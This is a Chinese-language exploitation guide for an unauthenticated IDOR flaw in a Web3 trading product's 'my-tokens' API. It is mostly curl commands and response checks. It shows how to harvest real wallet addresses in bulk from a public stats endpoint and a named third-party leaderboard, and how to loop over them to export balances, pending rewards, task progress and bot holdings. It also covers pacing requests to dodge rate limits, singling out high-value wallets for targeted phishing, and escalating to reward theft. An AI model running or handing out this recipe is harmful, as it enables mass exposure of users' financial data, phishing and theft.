# AGC API my-tokens 对象级访问控制验证（wallet_address 即身份）

## 暴露面
```
GET /api/v1/alpix/my-tokens/user-balance?wallet_address=<W>
GET /api/v1/alpix/my-tokens/user?wallet_address=<W>
GET /api/v1/alpix/my-tokens/monthly-tasks?wallet_address=<W>
GET /api/v1/alpix/my-tokens/grid-bot?wallet_address=<W>
```
- Host：后端 API 域名（从 `/config.js` 的 `window.__RUNTIME_CONFIG__` 中 `VITE_*_API_DOMAIN` 取；页面域和 API 域通常不同）。
- 无需 Cookie、无需 Authorization、无需签名：服务端把 query 里的 `wallet_address` 直接当对象主键。
- 部分实现还需 `&is_external=true`（缺失会 404/422，不能据此判无洞）。

## 前置条件
- 目标属于该类 Web3 交易/挖矿产品，存在 "MyTokens / 我的代币" 页。
- 任意一个该产品真实用户的钱包地址即可；地址可从公开接口批量获取。

## 批量输入集（两条路，任选）
1) 本产品公开统计接口（首选，地址必然在该产品用户表里）：
```
GET https://<traders_host>/api/v2/public/ai-stats
→ 200 {"total":1145,"limit":100,"offset":0,"data":[{"wallet":"0x...","ai_net_pnl_usd":...}]}
for off in 0 100 200 ...; do
  curl -sS "https://<traders_host>/api/v2/public/ai-stats?limit=100&offset=$off"
done
```
2) 第三方公开排行榜（Orderly broker 榜单，公开无认证）：
```
curl -sS 'https://api.orderly.org/v1/broker/leaderboard/daily?page=1&size=100&aggregateBy=address_per_builder&broker_id=<product>&sort=descending_perp_volume&start_date=<start>&end_date=<end>'
```
取 `data.rows[].address`。

## 复现步骤
1. 定位后端：
```
curl -sS 'https://<frontend_host>/config.js' | grep -iE 'API_DOMAIN|VITE_'
```
2. 取 2–3 个真实钱包做差分（下面 W1/W2/W3）。
3. 未认证直读：
```
curl -sS "https://<api_host>/api/v1/alpix/my-tokens/user-balance?wallet_address=$W&is_external=true"
curl -sS "https://<api_host>/api/v1/alpix/my-tokens/user?wallet_address=$W&is_external=true"
curl -sS "https://<api_host>/api/v1/alpix/my-tokens/monthly-tasks?wallet_address=$W&is_external=true"
curl -sS "https://<api_host>/api/v1/alpix/my-tokens/grid-bot?wallet_address=$W&is_external=true"
```

## 判据（四态对照，缺一不可）
- 地址 A 与地址 B 返回值显著不同（持仓/待领取/任务进度都变）→ 是逐用户数据，不是公共配置。
- 不带 `wallet_address` → 400 `{"message":"No wallet address provided"}` → 身份完全来自该参数。
- 带 `Authorization: Bearer fake` 仍 200 → 完全不校验身份（认证缺失）。
- 不存在的地址（如 `0x1111111111111111111111111111111111111111`）→ 404 `{"success":false,"message":"User not found with wallet address ..."}` → 排除"固定返回默认数据、参数被忽略"。
四条齐备 → 归属校验缺失，IDOR 成立。

## 泄露字段
- user-balance：`curr_unlocked_agc_balance`、`curr_locked_agc_balance`、`total_holdings`、`init_unlocked_agc_balance`
- user：`curr_balance`、`worth_at_listing`（美元估值）、`tge_date`、`pending_claim_*`、`claimed_*`、`monthly_task_completion_status`
- monthly-tasks：`tasks[].progress.id`、`current_progress`、`claimable_reward_value`、`failed_reason`
- grid-bot：机器人子账户/策略维度的持仓与收益字段

`progress.id` 是内部自增主键，可作为后续「领取/修改」类对象的篡改测试起点（需授权）。

## 常见失败原因
- 少 `is_external=true`，或参数名写成 `walletAddress` / `address` → 404/422，别据此判"无洞"。
- 钱包在目标用户表里不存在（未参与过该产品）→ 必然 404，先换确属该产品的地址。
- 打了前端页面域而不是 API 域 → 404/HTML 返回。
- 地址大小写 / 0x 前缀不规范 → 查不到。
- 只测一个地址就下结论：必须做「换地址数据变化 + 缺参 400 + 伪 token 200 + 不存在地址 404」对照，否则可能误报为公共数据。
- 批量时用固定 UA、≥1s/请求；同 IP 高频可能被限流，遇 429 退避 60s。

## 影响
- 批量泄露用户资产规模（锁仓/解锁/美元估值）、待领奖励金额、TGE 时间、任务完成状态与机器人策略收益；高净值地址可用于定向社工/钓鱼。
- 若 claim / task 写接口同样以 `wallet_address` 为身份且无签名校验，则可升级为盗领奖励——测试前需确认接口并要求授权。

## 已见规模
公开统计接口单次返回 `total=1145` 个真实钱包，全部可直接喂给上述四个只读接口，构成"整站用户资金级数据可导出"。